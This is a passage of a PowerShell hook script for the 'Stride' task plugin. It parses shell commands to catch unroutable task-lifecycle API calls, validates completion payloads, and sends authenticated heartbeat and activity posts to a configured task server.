        if ($f.Own.K -ceq '`') {
            if ($f.T -cne 'c') { $st.Bad = $true; return }
            Close-Line $f; Pop-Frame; return
        }
        Add-Text '$_STRIDE_SUBST_'; Push-Frame 'c' '`'
    }
    # I is on the second '<' of a heredoc opener. The delimiter follows
    # Get-StrideHeredocDelim; one it cannot derive makes the text unparsable.
    function Read-HeredocOpener {
        $dash = $false
        if ((Get-At ($st.I + 1)) -ceq '-') { $dash = $true; $st.I++ }
        while ((Get-At ($st.I + 1)) -cmatch '^[ \t]$') { $st.I++ }
        $q = ''; $w = ''; $any = $false
        while ($st.I + 1 -lt $n) {
            $c = Get-At ($st.I + 1); $e = Get-At ($st.I + 2)
            if ($q -ceq '' -and $c -cmatch '^[ \t\r\n;&|<>()]$') { break }
            $any = $true
            if ($c -ceq '\' -and $q -cne "'") {
                if ($e -ceq '' -or $e -ceq "`n") { $st.Bad = $true; return }
                if ($q -ceq 'a' -and "'`"\".IndexOf($e) -lt 0) { $st.Bad = $true; return }
                if ($q -ceq '"' -and '$`"\'.IndexOf($e) -lt 0) { $w += $c }
                else { $st.I++; $w += $e }
            }
            elseif ($q -cne '') { if ($c -ceq $(if ($q -ceq 'a') { "'" } else { $q })) { $q = '' } else { $w += $c } }
            elseif ($c -ceq '$' -and ($e -ceq "'" -or $e -ceq '"')) { $st.I++; $q = $(if ($e -ceq '"') { $e } else { 'a' }) }
            elseif ($c -ceq "'" -or $c -ceq '"') { $q = $c }
            else { $w += $c }
            $st.I++
        }
        if (-not $any -or $q -cne '') { $st.Bad = $true; return }
        $st.Docs.Enqueue(@{ Delim = $w; Dash = $dash })
    }
    # I is on a newline: skip the bodies of every heredoc opened before it.
    function Skip-HeredocBodies {
        while ($st.Docs.Count) {
            $doc = $st.Docs.Dequeue()
            while ($st.I + 1 -lt $n) {
                $from = $st.I + 1
                $end = $text.IndexOf([char]10, $from)
                if ($end -lt 0) { $end = $n }
                $line = $text.Substring($from, $end - $from)
                if ($doc.Dash) { $line = $line.TrimStart([char]9) }
                if ($line.EndsWith("`r")) { $line = $line.Substring(0, $line.Length - 1) }
                $st.I = $end
                if ($line -ceq $doc.Delim) { break }
            }
        }
    }
    # I is on a '<' or '>' in a command frame.
    function Read-Redirect([string]$Op) {
        $f = $st.F[$st.F.Count - 1]
        $two = Get-At ($st.I + 1)
        if ($two -ceq '(') {                                    # also in @<(
            Add-Text '$_STRIDE_SUBST_'; $st.I++; Push-Frame 'c' ')'; return
        }
        if ($f.Word.ToString() -cmatch '\A[0-9]+\z') { [void]$f.Word.Clear(); $f.Has = $false }
        Close-Word $f
        if ($Op -ceq '<' -and $two -ceq '<') {
            if ((Get-At ($st.I + 2)) -ceq '<') { $st.I += 2; $f.Redir = $true; return }
            $st.I++; Read-HeredocOpener; return
        }
        $f.Redir = $true
        if ($two -ceq '>' -or $two -ceq '|' -or $two -ceq '&') { $st.I++ }
    }

    $plain = [regex]::new('\G[A-Za-z0-9_/:?.,%+=@~{}!-][A-Za-z0-9_/:?#.,%+=@~{}!-]*')
    Push-Frame 'c' ''
    for ($st.I = 0; $st.I -lt $n -and -not $st.Bad; $st.I++) {
        $c = [string]$text[$st.I]
        $f = $st.F[$st.F.Count - 1]
        if ($f.T -ceq 'q') {
            if ($c -ceq '"') { Pop-Frame }
            elseif ($c -ceq '\') {
                $st.I++
                $e = Get-At $st.I
                if ($e -cne '' -and $e -cne "`n") { Add-Literal $e }
            }
            elseif ($c -ceq '$') { Read-Dollar $true }
            elseif ($c -ceq '`') { Read-Tick }
            else {
                $end = $text.IndexOfAny([char[]]'"\$`', $st.I)
                if ($end -lt 0) { $end = $n }
                Add-Literal $text.Substring($st.I, $end - $st.I)
                $st.I = $end - 1
            }
            continue
        }
        if ($f.T -ceq 'p' -or $f.T -ceq 'a') {
            if ($c -ceq '\') { $st.I++ }
            elseif ($c -ceq '"') { Push-Frame 'q' '' }
            elseif ($c -ceq '$') { Read-Dollar $false }
            elseif ($c -ceq '`') { Read-Tick }
            elseif ($c -ceq "'" -and $f.T -ceq 'p' -and $st.F[$st.F.Count - 2].T -cne 'q') { Read-Single $false }
            elseif ($f.T -ceq 'p' -and $c -ceq '}') { Pop-Frame }
            elseif ($f.T -ceq 'a' -and $c -ceq '(') { $f.Depth++ }
            elseif ($f.T -ceq 'a' -and $c -ceq ')') {
                if ($f.Depth -gt 0) { $f.Depth-- }
                elseif ((Get-At ($st.I + 1)) -ceq ')') { $st.I++; Pop-Frame }
                else { $st.Bad = $true }                    # $( (a) ), not arithmetic
            }
            continue
        }
        if ($c -ceq '\') {
            $st.I++
            $e = Get-At $st.I
            if ($e -cne '' -and $e -cne "`n") { Add-Literal $e }
        }
        elseif ($c -ceq ' ' -or $c -ceq "`t" -or $c -ceq "`r") { Close-Word $f }
        elseif ($c -ceq "`n") { Close-Line $f; Skip-HeredocBodies }
        elseif ($c -ceq '#' -and -not $f.Has) {
            $stops = if ($f.K -ceq '`') { [char[]]"`n``" } else { [char[]]"`n" }
            $end = $text.IndexOfAny($stops, $st.I)
            $st.I = if ($end -lt 0) { $n - 1 } else { $end - 1 }
        }
        elseif ($c -ceq "'") { Read-Single $false }
        elseif ($c -ceq '"') { $f.Has = $true; Push-Frame 'q' '' }
        elseif ($c -ceq '$') { Read-Dollar $false }
        elseif ($c -ceq '`') { Read-Tick }
        elseif ($c -ceq '<' -or $c -ceq '>') { Read-Redirect $c }
        elseif ($c -ceq '&' -and (Get-At ($st.I + 1)) -ceq '>') { Close-Word $f; $st.I++; Read-Redirect '>' }
        elseif ($c -ceq ';' -or $c -ceq '&' -or $c -ceq '|') { Close-Line $f }
        elseif ($c -ceq '(') {
            if (-not $f.Has -and $f.Line -ceq '' -and (Get-At ($st.I + 1)) -ceq '(') { $st.I++; Push-Frame 'a' '' }
            elseif ($f.Word.ToString() -cmatch '=\z') {     # array=(words)
                Push-Frame 'c' ')'
                $st.F[$st.F.Count - 1].Drop = $true
            }
            else { Close-Line $f; Push-Frame 'c' ')' }
        }
        elseif ($c -ceq ')') { Close-Line $f; if ($f.K -ceq ')') { Pop-Frame } }
        else {
            $m = $plain.Match($text, $st.I)
            if ($m.Success) { Add-Text $m.Value; $st.I += $m.Length - 1 }
            elseif ($c -ceq '#') { Add-Text '#' }
            else { Add-Text '_' }
        }
    }
    if ($st.Bad -or $st.F.Count -ne 1) { return '' }
    Close-Line $st.F[0]
    return ($st.Out -join "`n")
}

# (D473) The endpoint of a lifecycle call the shell WOULD issue but
# Get-StrideRoute cannot route, or ''. The caller refuses such a command before
# it is sent. The rules are the router's own, applied to the normalised text, so
# a quoted payload, a heredoc body, an echo or a grep is no more a lifecycle call
# here than it is there. This can refuse a command; it can never run a section
# or pick a task id.
function Get-StrideUnroutedLifecycle {
    param([string]$CommandText)
    if (-not $CommandText -or $CommandText -cnotlike '*/api/tasks/*') { return '' }
    if ($CommandText -cnotmatch 'curl|wget') { return '' }
    if ($CommandText -cnotmatch 'complete|mark_reviewed|claim') { return '' }
    $hit = Get-StrideScanHit (Get-StrideNormalCommand $CommandText)
    if ($hit) { return $hit.Endpoint }
    return ''
}

# (D481) How many lifecycle calls (claim, complete or mark_reviewed) the shell
# would send for $CommandText, counted up to 2: returns 0, 1 or 2. The caller
# refuses a count of 2 before anything is sent. The twin of stride-hook.sh's
# stride_lifecycle_call_count, rule for rule; that function says why it exists.
# Each normalised line is scanned after the lines before it that held no call,
# so an earlier assignment still reaches a later `curl $U`. Text that does not
# parse counts 0. This can refuse a command; it can never run a section or pick
# a task id.
function Get-StrideLifecycleCallCount {
    param([string]$CommandText)
    if (-not $CommandText -or $CommandText -cnotlike '*/api/tasks/*') { return 0 }
    if ($CommandText -cnotmatch 'curl|wget') { return 0 }
    if ($CommandText -cnotmatch 'complete|mark_reviewed|claim') { return 0 }
    $norm = Get-StrideNormalCommand $CommandText
    if (-not $norm) { return 0 }
    $ctx = ''
    $count = 0
    foreach ($line in ($norm -split "`n")) {
        $hit = Get-StrideScanHit ($ctx + $line)
        if ($hit) {
            $count++
            if ($count -ge 2) { break }
        } else {
            $ctx = $ctx + $line + "`n"
        }
    }
    return $count
}

# (D484) The payload file of the completion call in $CommandText, or '': the
# twin of stride-hook.sh's stride_completion_payload_file, rule for rule; that
# function says why it exists. Only a literal @file after -d, --data,
# --data-binary, --data-ascii or --json (or a short-option cluster ending in d)
# is read; an inline payload, @- and a quoted path give ''. A relative path is
# joined to $BaseDir. This half also takes a drive path (C:/x.json) as absolute.
function Get-StrideCompletionPayloadFile {
    param([string]$CommandText, [string]$BaseDir)
    if (-not $CommandText -or $CommandText -cnotlike '*/api/tasks/*/complete*') { return '' }
    $norm = Get-StrideNormalCommand $CommandText
    if (-not $norm) { return '' }
    $val = ''
    foreach ($line in ($norm -split "`n")) {
        if ($line -cnotlike '*/api/tasks/*/complete*') { continue }
        $next = $false
        foreach ($w in ($line -split '\s+')) {
            if ($w -eq '') { continue }
            if ($next) { $val = $w; break }
            if ($w -cmatch '^(-d|--data|--data-binary|--data-ascii|--json)$') { $next = $true }
            elseif ($w -cmatch '^(--data|--data-binary|--data-ascii|--json)=(.*)$') { $val = $Matches[2]; break }
            elseif ($w -cmatch '^-d(.+)$') { $val = $Matches[1]; break }
            elseif ($w -cmatch '^-[sSLkfvigN].*d$') { $next = $true }
            elseif ($w -cmatch '^-[sSLkfvigN][^d]*d(.+)$') { $val = $Matches[1]; break }
        }
        if ($val) { break }
    }
    if (-not $val.StartsWith('@') -or $val -eq '@' -or $val -eq '@-') { return '' }
    $path = $val.Substring(1)
    if ($path.StartsWith('/') -or $path -match '^[A-Za-z]:[/\\]') { return $path }
    return ($BaseDir.TrimEnd('/', '\') + '/' + $path)
}

$script:StrideSkipReasons = @('no_subagent_support', 'small_task_0_1_key_files', 'trivial_change_docs_only',
                              'self_reported_exploration', 'self_reported_review')
$script:StrideStepReasonCodes = @('decision_matrix_skip', 'ran_inline', 'hook_body_empty',
                                  'subsumed_by_task_spec', 'folded_into_prior_step', 'matrix_deviation')

# (D484) The property $Name of the parsed JSON object $Obj, or $null when $Obj is
# not an object or has no such property (Set-StrictMode makes reading a missing
# property an error).
function Get-StrideJsonField {
    param($Obj, [string]$Name)
    if ($null -eq $Obj -or $Obj -isnot [System.Management.Automation.PSCustomObject]) { return $null }
    $prop = $Obj.PSObject.Properties[$Name]
    if ($null -eq $prop) { return $null }
    return $prop.Value
}

# (D484) True when $Value is a JSON string (pwsh 7 reads an ISO 8601 string as a
# DateTime) or a JSON integer, as the server's validators mean them.
function Test-StrideJsonString { param($Value) return ($Value -is [string] -or $Value -is [datetime]) }
function Test-StrideJsonInteger {
    param($Value)
    if ($Value -is [int] -or $Value -is [long]) { return $true }
    if ($Value -is [double] -or $Value -is [decimal]) { return ($Value -eq [Math]::Floor($Value)) }
    return $false
}

# (D484) The fields of the completion payload in $Path that the Stride server
# would refuse with a 422, joined with ', ', or '' when it would accept them: the
# twin of stride-hook.sh's stride_completion_payload_problems, rule for rule. It
# names fields only and never echoes a value. A file that does not parse as a
# JSON object gives 'the payload (not a JSON object)'.
function Get-StrideCompletionPayloadProblems {
    param([string]$Path)
    try {
        $obj = (Get-Content -LiteralPath $Path -Raw -Encoding UTF8) | ConvertFrom-Json
    } catch { return 'the payload (not a JSON object)' }
    if ($obj -isnot [System.Management.Automation.PSCustomObject]) { return 'the payload (not a JSON object)' }
    $bad = New-Object System.Collections.Generic.List[string]
    foreach ($f in @('explorer_result', 'reviewer_result')) {
        $r = Get-StrideJsonField $obj $f
        if ($r -is [System.Management.Automation.PSCustomObject]) {
            $d = Get-StrideJsonField $r 'dispatched'
            $reason = Get-StrideJsonField $r 'reason'
            if ($d -is [bool] -and -not $d -and -not ($reason -is [string] -and $script:StrideSkipReasons -ccontains $reason)) {
                $bad.Add("$f.reason")
            }
        }
    }
    $stepsProp = $obj.PSObject.Properties['workflow_steps']
    if ($null -ne $stepsProp -and $null -ne $stepsProp.Value) {
        $steps = $stepsProp.Value
        if ($steps -isnot [array]) {
            $bad.Add('workflow_steps (not a list)')
        } else {
            for ($i = 0; $i -lt $steps.Count; $i++) {
                $st = $steps[$i]
                $isObj = $st -is [System.Management.Automation.PSCustomObject]
                $d = Get-StrideJsonField $st 'dispatched'
                if (-not $isObj -or -not (Test-StrideJsonString (Get-StrideJsonField $st 'name'))) {
                    $bad.Add("workflow_steps[$i].name")
                } elseif ($d -is [bool] -and $d) {
                    if (-not (Test-StrideJsonInteger (Get-StrideJsonField $st 'duration_ms'))) { $bad.Add("workflow_steps[$i].duration_ms") }
                } elseif ($d -is [bool]) {
                    if (-not (Test-StrideJsonString (Get-StrideJsonField $st 'reason'))) { $bad.Add("workflow_steps[$i].reason") }
                } else {
                    $bad.Add("workflow_steps[$i].dispatched")
                }
                $rc = Get-StrideJsonField $st 'reason_code'
                if ($isObj -and $null -ne $rc -and -not ($rc -is [string] -and $script:StrideStepReasonCodes -ccontains $rc)) {
                    $bad.Add("workflow_steps[$i].reason_code")
                }
            }
        }
    }
    return ($bad -join ', ')
}

# --- (W3188) Heartbeat-only path ---------------------------------------------
# Mirror of the block of the same name in stride-hook.sh, which carries the
# full rationale. hooks.json runs `stride-hook.sh heartbeat` before every tool
# call and `stride-hook.sh heartbeat-post` after it (W3189); on native Windows
# that execs this script with the same phase.
#
# THIS PATH NEVER READS STDIN: it is dispatched here, above the StreamReader
# that reads the hook input, and nothing below opens standard input. The tool
# input can hold a token. (W3405) One exception, after the post: while a turn's
# wait is on, the waiting signal takes the event name and the agent id from it.
#
# The post runs in a child process (`heartbeat-send <task id> <claim id>`) so
# the tool call never waits for it. The child re-reads the token from
# .stride_auth.md itself, so no secret ever rides in a command line. Its request
# matches the bash twin's byte for byte: method, path, Content-Type, User-Agent,
# Authorization and body.

$script:StrideHeartbeatInterval = 60
# (W3280) Hook outcome state for this hook run: the bash twin's
# STRIDE_ACTIVITY_DOWN, STRIDE_REVIEW_HELD_TID and STRIDE_OUTCOME_*.
$script:StrideActivityDown = $false
# The time this hook run's foreground activity posts took together, which
# share one 2-second budget (Invoke-StrideStepPost), and the last post's time.
$script:StrideActivitySpentMs = 0
$script:StrideLastPostMs = 0
# (W3378) The HTTP status of the last activity post, 000 when it got no answer;
# only the waiting signal's worker reads it.
$script:StrideLastPostCode = ''
$script:StrideReviewHeldTid = ''
$script:StrideOutcome = $null
$script:StrideHeartbeatUa = 'curl/8.0 (stride-heartbeat)'
# (W3189) The fixed stop text, ASCII on purpose (no BOM here, so Windows
# PowerShell 5.1 would misread an em dash); byte-identical to the bash twin.
$script:StrideStopNotice = 'this task is no longer yours - stop and run the next-task step'

# True when STRIDE_LIVE_REPORTING is 0, false, off or no, in any case.
function Test-StrideLiveReportingEnvOff {
    $v = [string]$env:STRIDE_LIVE_REPORTING
    return ($v -in @('0', 'false', 'off', 'no'))
}

# True when .stride.md holds a `live_reporting: off` line (or false, no, 0)
# outside a ``` fence.
function Test-StrideLiveReportingFileOff {
    if (-not (Test-Path -LiteralPath $StrideMd -PathType Leaf)) { return $false }
    $fence = $false
    foreach ($l in [IO.File]::ReadAllLines($StrideMd)) {
        if ($l -match '^[ \t]*```') { $fence = -not $fence; continue }
        if ((-not $fence) -and ($l -imatch '^live_reporting:[ \t]*(off|false|no|0)[ \t]*\z')) { return $true }
    }
    return $false
}

# TASK_ID, TASK_CLAIM_ID and AGENT_NAME from the env cache, read the same
# quote-aware way the bash twin reads them: a record starts only outside
# quotes, so a forged line inside a multi-line description is skipped, and only
# single-line values with no embedded quote are taken. The last record wins.
function Read-HeartbeatCache {
    $r = @{ TaskId = ''; ClaimId = ''; Agent = '' }
    if (-not (Test-Path -LiteralPath $EnvCache -PathType Leaf)) { return $r }
    $text = [IO.File]::ReadAllText($EnvCache, [Text.Encoding]::GetEncoding(28591))
    $inq = $false
    $esc = $false
    foreach ($line in ($text -split "`n")) {
        if (-not $inq) {
            foreach ($k in @('TASK_ID', 'TASK_CLAIM_ID', 'AGENT_NAME')) {
                if (-not $line.StartsWith("$k=", [StringComparison]::Ordinal)) { continue }
                $v = $line.Substring($k.Length + 1)
                if ($v.EndsWith("`r")) { $v = $v.Substring(0, $v.Length - 1) }
                $val = ''
                if ($v.Length -ge 2 -and $v.StartsWith("'") -and $v.EndsWith("'")) {
                    $inner = $v.Substring(1, $v.Length - 2)
                    if ($inner.IndexOf("'") -lt 0) { $val = $inner }
                }
                switch ($k) {
                    'TASK_ID' { $r.TaskId = $val }
                    'TASK_CLAIM_ID' { $r.ClaimId = $val }
                    'AGENT_NAME' { $r.Agent = $val }
                }
            }
        }
        foreach ($ch in $line.ToCharArray()) {
            if ($inq) { if ($ch -eq [char]39) { $inq = $false } }
            elseif ($esc) { $esc = $false }
            elseif ($ch -eq [char]92) { $esc = $true }
            elseif ($ch -eq [char]39) { $inq = $true }
        }
    }
    return $r
}

# True when a heartbeat is due: the stamp is missing, unreadable, not a number,
# more than 60 seconds old, or in the future.
function Test-HeartbeatDue {
    param([string]$Stamp, [long]$Now)
    if (-not (Test-Path -LiteralPath $Stamp -PathType Leaf)) { return $true }
    $last = ''
    try { $last = ([IO.File]::ReadAllText($Stamp) -split "`n")[0] } catch { return $true }
    if ($last.EndsWith("`r")) { $last = $last.Substring(0, $last.Length - 1) }
    if ($last -notmatch '^[0-9]{1,12}\z') { return $true }
    $age = $Now - [long]$last
    return (($age -gt $script:StrideHeartbeatInterval) -or ($age -lt 0))
}

# The plugin version from .claude-plugin/plugin.json beside this script, or ''.
function Get-StridePluginVersion {
    try {
        $manifest = Join-Path (Join-Path (Split-Path -Parent $PSCommandPath) '..') '.claude-plugin/plugin.json'
        if (-not (Test-Path -LiteralPath $manifest -PathType Leaf)) { return '' }
        foreach ($l in [IO.File]::ReadAllLines($manifest)) {
            if ($l -match '^\s*"version"\s*:\s*"([^"]*)"') {
                $v = $Matches[1]
                if ($v -cmatch '^[0-9A-Za-z.+-]{1,40}\z') { return $v }
                return ''
            }
        }
    } catch { }
    return ''
}

# The request body, built by hand in the bash twin's fixed key order.
# (W3273) -Events, optional, is the events list without its brackets, for a
# step event; the heartbeat passes none and its bytes are unchanged.
function New-HeartbeatBody {
    param([string]$ClaimId, [string]$Agent, [string]$Version, [string]$Events = '')
    if (-not $Events) { $Events = '{"step":"heartbeat"}' }
    $b = '{"claim_id":' + $ClaimId
    if ($Agent -cmatch '^[A-Za-z0-9 ._:()/+-]{1,255}\z') { $b += ',"agent_name":"' + $Agent + '"' }
    $b += ',"events":[' + $Events + ']'
    if ($Version) { $b += ',"client":{"plugin":"stride","version":"' + $Version + '"}' }
    return ($b + '}')
}

# The production API URL and token from .stride_auth.md and nothing else: no
# fallback to the tool input, whose text a project can shape. Every request this
# script makes takes them from here (D599), and a caller that gets an empty Url
# or Token sends nothing. Validated so a CR or LF never reaches a header.
function Read-HeartbeatAuth {
    $r = @{ Url = ''; Token = '' }
    $auth = Join-Path $ProjectDir '.stride_auth.md'
    if (-not (Test-Path -LiteralPath $auth -PathType Leaf)) { return $r }
    $url = ''
    $tok = ''
    foreach ($l in [IO.File]::ReadAllLines($auth)) {
        if (-not $url -and $l -match '\*\*API URL:\*\*' -and $l -match '`https?://[^`]*|https?://[^`<>)"\s]+') { $url = $Matches[0].TrimStart('`') }
        if (-not $tok -and $l -match '\*\*API Token:\*\*' -and $l -match '`([^`]+)`') { $tok = $Matches[1] }
    }
    if ($url.EndsWith('/')) { $url = $url.Substring(0, $url.Length - 1) }
    # Plain http only to a loopback API: the token rides in every heartbeat, so
    # it never crosses a network in clear. The host is anchored exactly, as the
    # attachment fetch anchors it, with an optional port and path; a prefix
    # match would admit a DNS name such as 127.0.0.1.example.com.
    if (($url -cmatch '^https?://[A-Za-z0-9._:-]+(/[A-Za-z0-9._/-]*)?\z') -and
        (($url -cmatch '^https://') -or ($url -cmatch '^http://(localhost|127\.0\.0\.1)(:[0-9]+)?(/[A-Za-z0-9._/-]*)?\z'))) { $r.Url = $url }
    if ($tok -cmatch '^[A-Za-z0-9._~+/=-]+\z') { $r.Token = $tok }
    if ($r.Url -like 'http://*' -and $PSVersionTable.PSVersion.Major -ge 6) {
        # (D599) PowerShell 7 sends even a request to this computer through a
        # proxy named in http_proxy; Windows PowerShell never does.
        [System.Net.Http.HttpClient]::DefaultProxy = New-Object System.Net.WebProxy
    }
    return $r
}

# One line to .stride/heartbeat.log, rotated once past 64 KiB. Fixed fields
# only: never the token, a header or a response body.
function Write-HeartbeatLog {
    param([string]$Line)
    try {
        $dir = Get-StrideDir
        New-Item -ItemType Directory -Force -Path $dir | Out-Null
        $log = Join-Path $dir 'heartbeat.log'
        if ((Test-Path -LiteralPath $log -PathType Leaf) -and ((Get-Item -LiteralPath $log).Length -gt 65536)) {
            Move-StrideStateFile -Tmp $log -Dest "$log.1"
        }
        $ts = [DateTime]::UtcNow.ToString("yyyy-MM-dd'T'HH:mm:ss'Z'", [Globalization.CultureInfo]::InvariantCulture)
        $null = Write-StrideStateFile -Dest $log -Text "$ts $Line`n" -Append
    } catch { }
}

# (W3189) True for the 409 codes that mean this agent no longer holds the
# claim. Any other 409 still stops the heartbeat, with no notice.
function Test-HeartbeatStopCode {
    param([string]$Code)
    return ($Code -cin @('claim_released', 'claim_expired', 'not_claim_holder'))
}

# (W3189) Leaves .stride/.heartbeat-notice holding "tid:cid code", written to a
# temp file and moved so a reader never sees half a line.
function Write-HeartbeatNotice {
    param([string]$TaskId, [string]$ClaimId, [string]$Code)
    $dir = Get-StrideDir
    $null = Write-StrideStateFile -Dest (Join-Path $dir '.heartbeat-notice') -Text "${TaskId}:${ClaimId} $Code`n"
}

# (W3189) The one line the PostToolUse heartbeat prints for a stop notice: exit
# 0 with additionalContext for the model and systemMessage for the user. No
# decision or continue key, so the tool call is never blocked.
function Get-HeartbeatStopJson {
    return ('{"hookSpecificOutput":{"hookEventName":"PostToolUse","additionalContext":"' + $script:StrideStopNotice +
        '"},"systemMessage":"' + $script:StrideStopNotice + '"}')
}

# (W3189) Hands a pending stop notice to the agent exactly once. Claimed by a
# rename, so of two racing heartbeats only one prints; printed only while the
# env cache still names the same task:claim pair, else dropped. Runs before the
# due check and whatever STRIDE_LIVE_REPORTING says.
function Invoke-HeartbeatNoticeDelivery {
    $dir = Get-StrideDir
    $notice = Join-Path $dir '.heartbeat-notice'
    if (-not (Test-Path -LiteralPath $notice -PathType Leaf)) { return }
    $taken = Join-Path $dir ('.heartbeat-notice-taken.' + $PID)
    try { [IO.File]::Move($notice, $taken) } catch { return }
    $line = ''
    try { $line = ([IO.File]::ReadAllText($taken) -split "`n")[0] } catch { }
    Remove-Item -Force -LiteralPath $taken -ErrorAction SilentlyContinue
    if ($line.EndsWith("`r")) { $line = $line.Substring(0, $line.Length - 1) }
    $pair = ($line -split ' ', 2)[0]
    $c = Read-HeartbeatCache
    if (-not $c.TaskId -or -not $c.ClaimId) { return }
    if ($pair -cne ($c.TaskId + ':' + $c.ClaimId)) { return }
    [Console]::Out.Write((Get-HeartbeatStopJson) + "`n")
    [Console]::Out.Flush()
}

# The post, run in the `heartbeat-send` child. Always returns; never throws.
function Send-StrideHeartbeat {
    param([string]$TaskId, [string]$ClaimId)
    if ($TaskId -notmatch '^[0-9]{1,18}\z' -or $ClaimId -notmatch '^[0-9]{1,18}\z') { return }
    $auth = Read-HeartbeatAuth
    if (-not $auth.Url -or -not $auth.Token) { return }
    $cache = Read-HeartbeatCache
    $body = New-HeartbeatBody -ClaimId $ClaimId -Agent $cache.Agent -Version (Get-StridePluginVersion)
    Invoke-StrideActivityPost -TaskId $TaskId -ClaimId $ClaimId -Body $body -Url $auth.Url -Token $auth.Token
}

# (W3273) One activity request and its answer, shared by the heartbeat and the
# step events: the bash twin's stride_heartbeat_send. -Label, optional, is the
# step a step event reports (claim or complete): its log lines name it, and an
# accepted step post also refreshes the heartbeat stamp. Never throws.
# (W3280) -NoNotice: a 409 stops the pair as usual but leaves no stop notice,
# for a before_review post after a completion. A post that got no answer sets
# $script:StrideActivityDown, so the rest of this hook run posts no more steps.
# -TimeoutSec is the request's limit (2 unless Invoke-StrideStepPost lowers it),
# and $script:StrideLastPostMs the time the request took.
function Invoke-StrideActivityPost {
    param([string]$TaskId, [string]$ClaimId, [string]$Body, [string]$Url, [string]$Token, [string]$Label = '',
        [switch]$NoNotice, [int]$TimeoutSec = 2)
    $dir = Get-StrideDir
    $who = if ($Label) { "task=$TaskId step=$Label" } else { "task=$TaskId" }
    $code = '000'
    $text = ''
    $transport = ''
    if ($TimeoutSec -lt 1 -or $TimeoutSec -gt 2) { $TimeoutSec = 2 }
    $script:StrideLastPostMs = 0
    $sw = [Diagnostics.Stopwatch]::StartNew()
    try {
        $resp = Invoke-WebRequest -Uri ($Url + '/api/tasks/' + $TaskId + '/activity') -Method Post `
            -Headers @{ Authorization = 'Bearer ' + $Token } -ContentType 'application/json' `
            -Body ([Text.Encoding]::UTF8.GetBytes($body)) -UserAgent $script:StrideHeartbeatUa `
            -UseBasicParsing -TimeoutSec $TimeoutSec -MaximumRedirection 0 -ErrorAction Stop
        $code = ([int]$resp.StatusCode).ToString()
        $content = $resp.Content
        if ($content -is [byte[]]) { $content = [Text.Encoding]::UTF8.GetString($content) }
        $text = [string]$content
    } catch {
        $ex = $_.Exception
        $hasResponse = $false
        try {
            if ($ex.PSObject.Properties.Match('Response').Count -gt 0 -and $null -ne $ex.Response) {
                $code = ([int]$ex.Response.StatusCode).ToString()
                $hasResponse = $true
            }
        } catch { }
        if ($hasResponse) {
            try {
                if ($_.ErrorDetails -and $_.ErrorDetails.Message) {
                    $text = [string]$_.ErrorDetails.Message
                } elseif ($ex.Response -is [System.Net.WebResponse]) {
                    $reader = New-Object System.IO.StreamReader($ex.Response.GetResponseStream())
                    $text = $reader.ReadToEnd()
                }
            } catch { }
        } else {
            $msg = [string]$ex.Message
            $transport = if ($msg -match '(?i)time(d)?[ -]?out|canceled|cancelled') { 'timeout' } else { 'transport' }
        }
    }
    $sw.Stop()
    $script:StrideLastPostMs = [long]$sw.ElapsedMilliseconds
    $script:StrideLastPostCode = $code
    if ($code -eq '000') { $script:StrideActivityDown = $true }
    $err = ''
    if ($text -match '"error"\s*:\s*"([a-z_]{1,40})"') { $err = $Matches[1] }
    if ($code -match '^2[0-9][0-9]\z') {
        Remove-Item -Force -LiteralPath (Join-Path $dir '.heartbeat-404') -ErrorAction SilentlyContinue
        if ($text -notmatch '"directive"\s*:\s*null') { Write-HeartbeatLog "$who http=$code directive_ignored" }
        if ($Label) {
            $null = Write-HeartbeatStamp -Stamp (Join-Path $dir '.heartbeat-last') -Value ([DateTimeOffset]::UtcNow.ToUnixTimeSeconds())
        }
    } elseif ($code -eq '404') {
        $marker = Join-Path $dir '.heartbeat-404'
        # Test-Path calls a link to nothing an existing file.
        if (-not (Test-Path -LiteralPath $marker) -or (Test-StrideLink -Path $marker)) {
            $null = Write-StrideStateFile -Dest $marker -Text ''
            $e404 = if ($err) { $err } else { 'not_found' }
            Write-HeartbeatLog "$who http=404 error=$e404 (logged once)"
        }
    } elseif ($code -eq '409') {
        # (W3189) The three claim-gone codes also leave a stop notice.
        if ((-not $NoNotice) -and (Test-HeartbeatStopCode -Code $err)) { Write-HeartbeatNotice -TaskId $TaskId -ClaimId $ClaimId -Code $err }
        $null = Write-StrideStateFile -Dest (Join-Path $dir '.heartbeat-stopped') -Text "${TaskId}:${ClaimId}`n"
        $e409 = if ($err) { $err } else { 'conflict' }
        Write-HeartbeatLog "$who http=409 error=$e409 stopped"
    } elseif ($transport) {
        Write-HeartbeatLog "$who http=000 error=$transport"
    } else {
        $suffix = if ($err) { " error=$err" } else { '' }
        Write-HeartbeatLog "$who http=$code$suffix"
    }
}

# (W3261) SHA-256 of a string (UTF-8) as 64 lowercase hex characters.
function Get-StrideSha256Hex {
    param([string]$Text)
    $sha = [Security.Cryptography.SHA256]::Create()
    try {
        $bytes = $sha.ComputeHash((New-Object System.Text.UTF8Encoding($false)).GetBytes($Text))
    } finally { $sha.Dispose() }
    return (($bytes | ForEach-Object { '{0:x2}' -f $_ }) -join '')
}

# (W3261) True when a runtime session id is safe to hash: 1 to 64 characters
# of [A-Za-z0-9_.:-], the loop-state charset.
function Test-StrideSessionIdOk {
    param([string]$Id)
    return ($Id -cmatch '^[A-Za-z0-9_.:-]{1,64}\z')
}

# (W3261) The session key: the SHA-256 hex of the runtime session id, never the
# id itself. CLAUDE_SESSION_ID wins; else the hash the stdin-reading Bash path
# left in .stride/.session-key. This path never reads the hook input.
function Get-StrideSessionKey {
    $key = ''
    $envId = [string]$env:CLAUDE_SESSION_ID
    if (Test-StrideSessionIdOk -Id $envId) {
        $key = Get-StrideSha256Hex -Text $envId
    } else {
        $file = Join-Path (Get-StrideDir) '.session-key'
        if (Test-Path -LiteralPath $file -PathType Leaf) {
            try { $key = ([IO.File]::ReadAllText($file) -split "`n")[0] } catch { $key = '' }
            if ($key.EndsWith("`r")) { $key = $key.Substring(0, $key.Length - 1) }
        }
    }
    if ($key -cmatch '^[0-9a-f]{64}\z') { return $key }
    return ''
}

# (W3261) The session-signal body, built by hand in the bash twin's key order.
function New-SessionSignalBody {
    param([string]$Key, [string]$Agent, [string]$Activity, [string]$Version)
    $b = '{"session_key":"' + $Key + '"'
    if ($Agent -cmatch '^[A-Za-z0-9 ._:()/+-]{1,255}\z') { $b += ',"agent_name":"' + $Agent + '"' }
    if ($Activity -ceq 'after_review' -or $Activity -ceq 'after_goal') { $b += ',"activity":"' + $Activity + '"' }
    if ($Version) { $b += ',"client":{"plugin":"stride","version":"' + $Version + '"}' }
    return ($b + '}')
}

# (W3261) The child half of the session signal. It never writes a stop notice
# and never stops anything: a session has no claim to lose.
function Send-StrideSessionSignal {
